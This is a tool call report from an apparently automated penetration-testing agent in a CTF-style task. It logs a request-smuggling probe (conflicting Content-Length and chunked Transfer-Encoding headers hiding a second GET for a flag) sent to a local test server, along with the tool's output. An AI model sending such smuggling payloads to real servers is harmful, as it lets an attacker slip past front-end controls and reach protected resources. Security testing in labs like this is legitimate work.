# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-21
- **Identifier**: cl_te_smuggling_probe
- **Call ID**: 3Ig0R5NwNXad08CuPX7L71Fkwbt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
context-line: 5
https: "no"
match-request: "no"
packet: "POST /post.php?id=EternalBlue HTTP/1.1\r\nHost: 127.0.0.1:32798\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /post.php?id=flag HTTP/1.1\r\nHost: 127.0.0.1:32798\r\n\r\n"
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32798/post.php?id=EternalBlue
[info] 127.0.0.1:32798 is open
[info] response body size: 7600
[info] dns cost: 143ns; connect time: 311.99µs; server time(firstByte arrival): 2.840747ms; total: 4.256084ms
[info] HTTP/1.1 200 OK
[info] save req[size:175] to /home/djx/yakit-projects/temp/req-packet-1417820503.txt
[info] save rsp[size:7818] to /home/djx/yakit-projects/temp/rsp-packet-2441519710.txt
``````````

## STDERR

(empty)
